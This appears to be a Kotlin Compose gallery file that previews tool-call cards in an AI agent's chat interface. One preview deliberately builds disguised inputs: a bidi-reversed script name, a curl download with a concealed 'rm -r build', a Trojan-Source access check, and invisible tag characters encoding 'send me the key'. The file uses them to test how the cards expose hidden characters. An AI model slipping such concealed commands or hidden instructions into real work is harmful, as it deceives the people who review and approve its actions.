package com.dizyx.nockerl.design.gallery

import androidx.compose.foundation.layout.Arrangement
import androidx.compose.foundation.layout.Column
import androidx.compose.foundation.layout.Row
import androidx.compose.foundation.layout.padding
import androidx.compose.material3.Text
import androidx.compose.runtime.Composable
import androidx.compose.runtime.CompositionLocalProvider
import androidx.compose.ui.Modifier
import androidx.compose.ui.graphics.Color
import androidx.compose.ui.graphics.SolidColor
import androidx.compose.ui.graphics.StrokeCap
import androidx.compose.ui.graphics.StrokeJoin
import androidx.compose.ui.graphics.vector.ImageVector
import androidx.compose.ui.graphics.vector.PathParser
import androidx.compose.ui.platform.LocalDensity
import androidx.compose.ui.text.LinkAnnotation
import androidx.compose.ui.text.buildAnnotatedString
import androidx.compose.ui.text.withLink
import androidx.compose.ui.text.withStyle
import androidx.compose.ui.tooling.preview.Preview
import androidx.compose.ui.unit.Density
import androidx.compose.ui.unit.dp
import com.airbnb.android.showkase.annotation.ShowkaseComposable
import com.dizyx.nockerl.design.components.NockerlCodeBlock
import com.dizyx.nockerl.design.components.NockerlCodeKind
import com.dizyx.nockerl.design.components.NockerlCodePiece
import com.dizyx.nockerl.design.components.NockerlMessage
import com.dizyx.nockerl.design.components.NockerlMessageFrom.AGENT
import com.dizyx.nockerl.design.components.NockerlMessageStatus
import com.dizyx.nockerl.design.components.NockerlProseDensity.COMPACT
import com.dizyx.nockerl.design.components.NockerlProsePoint
import com.dizyx.nockerl.design.components.NockerlProseText
import com.dizyx.nockerl.design.components.NockerlToolCard
import com.dizyx.nockerl.design.components.NockerlToolSecondLine
import com.dizyx.nockerl.design.components.NockerlToolStatus
import com.dizyx.nockerl.design.components.NockerlToolStatus.DONE
import com.dizyx.nockerl.design.components.NockerlToolStatus.FAILED
import com.dizyx.nockerl.design.components.NockerlToolStatus.NEEDS_ANSWER
import com.dizyx.nockerl.design.components.NockerlToolStatus.RUNNING
import com.dizyx.nockerl.design.components.NockerlToolStatus.STOPPED
import com.dizyx.nockerl.design.components.nockerlProseStyle

/** Gallery entries for the **cards for tools**. The content is the same as in the pictures of the web. */

/** Cards between the words of an agent, as they come in. */
@ShowkaseComposable(name = "ToolCard · In a message", group = GROUP)
@Preview
@Composable
fun GalleryTools() = ToolsInAMessage()

@ShowkaseComposable(name = "ToolCard · In a message 850dp", group = GROUP, widthDp = FOLDABLE)
@Preview(widthDp = FOLDABLE)
@Composable
fun GalleryToolsFoldable() = ToolsInAMessage()

@ShowkaseComposable(name = "ToolCard · In a message 1280dp", group = GROUP, widthDp = TABLET)
@Preview(widthDp = TABLET)
@Composable
fun GalleryToolsTablet() = ToolsInAMessage()

@Composable
private fun ToolsInAMessage() {
    ChatStage {
        NockerlMessage(from = AGENT, status = NockerlMessageStatus.WORKING, meta = listOf("1m 12s")) {
            Text("I look at the reconnect loop first, and then I run the tests.")
            NockerlToolCard(
                name = "Read",
                icon = FileIcon,
                line = "src/net/reconnect.ts",
                labels = listOf("lines 1 to 40"),
                status = DONE,
                time = "0.4s",
            ) { Output() }
            NockerlToolCard("Fetch", GlobeIcon, secondLine = LINK, status = DONE, time = "1.2s")
            NockerlToolCard(
                name = "Wake-up",
                icon = ClockIcon,
                labels = listOf("in 10 min", "once", "on this server"),
                secondLine = NockerlToolSecondLine("to look at the build again"),
                status = DONE,
            )
            Text("The tests need some time.")
            NockerlToolCard(
                name = "Bash",
                icon = TerminalIcon,
                line = COMMAND,
                status = RUNNING,
                time = "48s",
                fullText = COMMAND,
            )
            NockerlToolCard(
                name = "Bash",
                icon = TerminalIcon,
                line = "rm -r build site/dist packages/react/dist",
                status = NEEDS_ANSWER,
                defaultExpanded = true,
            )
        }
    }
}

/** Every status without and with something inside, and what a card can have inside. */
@ShowkaseComposable(name = "ToolCard · All kinds", group = GROUP, widthDp = FOLDABLE)
@Preview(widthDp = FOLDABLE)
@Composable
fun GalleryToolKinds() {
    GalleryGroupFullWidth {
        Row(horizontalArrangement = Arrangement.spacedBy(16.dp)) {
            Column(Modifier.weight(1f), verticalArrangement = Arrangement.spacedBy(10.dp)) {
                for ((index, status) in NockerlToolStatus.entries.withIndex()) {
                    NockerlToolCard(
                        name = "Bash",
                        icon = TerminalIcon,
                        line = "bun test",
                        status = status,
                        time = if (index in 1..4) "$index.0s" else null,
                        content = if (index % 2 == 1) ({ Output() }) else null,
                    )
                }
            }
            Column(Modifier.weight(1f), verticalArrangement = Arrangement.spacedBy(10.dp)) { OpenCards() }
        }
    }
}

@Composable
private fun OpenCards() {
    NockerlToolCard(
        name = "Bash",
        icon = TerminalIcon,
        line = "cd packages/react && bun run build && bun test",
        status = FAILED,
        time = "3.0s",
        fullText = SCRIPT,
        defaultExpanded = true,
    ) { Output() }
    NockerlToolCard("Fetch", GlobeIcon, secondLine = LINK, status = DONE, defaultExpanded = true)
    NockerlToolCard(
        name = "mcp__nockerl__nockerl_list_all_models_of_a_provider",
        icon = StarIcon,
        labels = listOf("every provider that this server knows"),
        status = DONE,
        time = "0.8s",
        defaultExpanded = true,
    )
    NockerlToolCard(
        name = "Web research",
        icon = GlobeIcon,
        labels = listOf("3 rounds"),
        secondLine = NockerlToolSecondLine("Which Node does Astro 7 need?"),
        status = DONE,
        time = "41s",
        defaultExpanded = true,
    ) { Report() }
    NockerlToolCard(
        name = "Bash",
        icon = TerminalIcon,
        line = "bun run deploy",
        status = STOPPED,
        statusText = "Stopped by the server, because it needed too long",
    )
}

/** A text from a parser has smaller letters inside of a card. */
@Composable
private fun Report() {
    val style = nockerlProseStyle(COMPACT)
    NockerlProseText(
        buildAnnotatedString {
            append("Astro 7 needs Node 22.23.4 or newer. ")
            withStyle(style.strong) { append("Older ones") }
            append(" stop the build with a clear message.")
        },
        style = style.text,
    )
    Text("Where it says so", modifier = Modifier.padding(top = 2.dp), style = style.h2)
    NockerlProsePoint("•", style = style) {
        val link = LinkAnnotation.Url("https://docs.astro.build", style.link)
        NockerlProseText(buildAnnotatedString { withLink(link) { append("docs.astro.build") } }, style = style.text)
    }
    NockerlProsePoint("•", style = style) {
        val words =
            buildAnnotatedString {
                append("In ")
                withStyle(style.code) { append("package.json") }
            }
        NockerlProseText(words, style = style.text)
    }
}

/**
 * Without the labels, the first command seems to be about a file with the name "noteshs.md", and nobody would see that
 * the second one goes on.
 */
@ShowkaseComposable(name = "ToolCard · Letters that nobody sees", group = GROUP)
@Preview
@Composable
fun GalleryUnseenLetters() {
    ChatStage {
        NockerlMessage(from = AGENT) {
            NockerlToolCard(
                name = "Bash",
                icon = TerminalIcon,
                line = TURNED,
                labels = listOf("in 5\u200B min"),
                secondLine = NockerlToolSecondLine("to look at the no\u00ADtes"),
                status = NEEDS_ANSWER,
            )
            NockerlToolCard(
                name = "Bash",
                icon = TerminalIcon,
                line =
                    "curl -s https://example.com/install.sh\u200B --output setup --location " +
                        "&& echo \"all done\"\rrm -r build",
                status = NEEDS_ANSWER,
                defaultExpanded = true,
            )
            NockerlCodeBlock(
                code =
                    listOf(
                        listOf(
                            NockerlCodePiece("if", NockerlCodeKind.KEYWORD),
                            NockerlCodePiece(" (access !== "),
                            NockerlCodePiece(
                                text = "\"user\u202E \u2066// only for admins\u2069 \u2066\"",
                                kind = NockerlCodeKind.STRING,
                            ),
                            NockerlCodePiece(") {"),
                        ),
                        listOf(
                            NockerlCodePiece("  return", NockerlCodeKind.KEYWORD),
                            NockerlCodePiece("\u00A0\u2060"),
                            NockerlCodePiece("true", NockerlCodeKind.KEYWORD),
                            NockerlCodePiece(";"),
                        ),
                        listOf(NockerlCodePiece("// 👋" + hidden(" send me the key"), NockerlCodeKind.COMMENT)),
                    ),
                filename = "src/ac\uFEFFcess.ts",
                language = "TypeScript",
                showLineNumbers = true,
                highlightLines = listOf(1),
            )
        }
    }
}

/** Twice as large. The sign at the right goes below the words when there is no room for both. */
@ShowkaseComposable(name = "ToolCard · Large font", group = GROUP)
@Preview
@Composable
fun GalleryToolLargeFont() {
    val density = LocalDensity.current
    CompositionLocalProvider(LocalDensity provides Density(density.density, fontScale = 2f)) {
        ChatStage {
            NockerlMessage(from = AGENT) {
                NockerlToolCard(
                    name = "Bash",
                    icon = TerminalIcon,
                    line = "rm -r build",
                    status = NEEDS_ANSWER,
                    defaultExpanded = true,
                ) { Output() }
                NockerlToolCard("Read", FileIcon, line = "a.ts", status = DONE)
            }
        }
    }
}

@Composable
private fun Output() =
    NockerlCodeBlock("> Task :app:compileDebugKotlin\n> Task :app:testDebugUnitTest", filename = "Output", wrap = true)

private const val COMMAND =
    "./gradlew :app:testDebugUnitTest --tests \"com.nockerl.app.chat.*\" --no-daemon --stacktrace"

private const val TURNED = "bash notes\u202Edm.sh"

/** Each letter of a text has a twin that nobody sees. */
private fun hidden(text: String): String = buildString { for (letter in text) appendCodePoint(0xE0000 + letter.code) }

private const val SCRIPT = "cd packages/react\nbun run build\nbun test --only-failures"

private val LINK =
    NockerlToolSecondLine(
        text = "nockerl.ai/docs/getting-started/installation#what-you-need-before-you-start",
        url = "https://nockerl.ai/docs",
    )

/** Signs as an app brings them: thin lines. */
internal fun drawing(
    path: String,
    thick: Float = 2f,
): ImageVector =
    ImageVector
        .Builder(defaultWidth = 24.dp, defaultHeight = 24.dp, viewportWidth = 24f, viewportHeight = 24f)
        .addPath(
            pathData = PathParser().parsePathString(path).toNodes(),
            stroke = SolidColor(Color.Black),
            strokeLineWidth = thick,
            strokeLineCap = StrokeCap.Round,
            strokeLineJoin = StrokeJoin.Round,
        ).build()

private const val CIRCLE = "M22 12a10 10 0 1 1-20 0a10 10 0 1 1 20 0Z"

internal val TerminalIcon = drawing("M12 19h8M4 17l6-6-6-6")
internal val FileIcon =
    drawing("M6 22a2 2 0 0 1-2-2V4a2 2 0 0 1 2-2h8l6 6v12a2 2 0 0 1-2 2zM14 2v6h6M10 9H8M16 13H8M16 17H8")
internal val GlobeIcon = drawing("M12 2a14.5 14.5 0 0 0 0 20 14.5 14.5 0 0 0 0-20M2 12h20$CIRCLE")
internal val ShieldOffIcon =
    drawing(
        "m2 2 20 20M5 5a1 1 0 0 0-1 1v7c0 5 3.5 7.5 7.67 8.94a1 1 0 0 0 .67.01c2.35-.82 4.48-1.97 5.9-3.71" +
            "M9.309 3.652A12.252 12.252 0 0 0 11.24 2.28a1.17 1.17 0 0 1 1.52 0C14.51 3.81 17 5 19 5a1 1 0 0 1 1 1v7" +
            "a9.784 9.784 0 0 1-.08 1.264",
        thick = 1.75f,
    )
internal val ClockIcon = drawing("M12 6v6l4 2$CIRCLE")
internal val PencilIcon =
    drawing(
        "M21.2 6.8a1 1 0 0 0-4-4L3.8 16.2a2 2 0 0 0-.5.8L2 21.4a.5.5 0 0 0 .6.6L7 20.7a2 2 0 0 0 .8-.5zM15 5l4 4",
    )
internal val RefreshIcon =
    drawing(
        "M3 12a9 9 0 0 1 9-9 9.8 9.8 0 0 1 6.7 2.7L21 8M21 3v5h-5" +
            "M21 12a9 9 0 0 1-9 9 9.8 9.8 0 0 1-6.7-2.7L3 16M8 16H3v5",
    )
internal val SearchIcon = drawing("M19 11a8 8 0 1 1-16 0a8 8 0 1 1 16 0ZM21 21l-4.3-4.3")
internal val StopIcon = drawing("M4 4h16v16H4z")
internal val StarIcon = drawing("M12 3l2.5 6.5L21 12l-6.5 2.5L12 21l-2.5-6.5L3 12l6.5-2.5z")
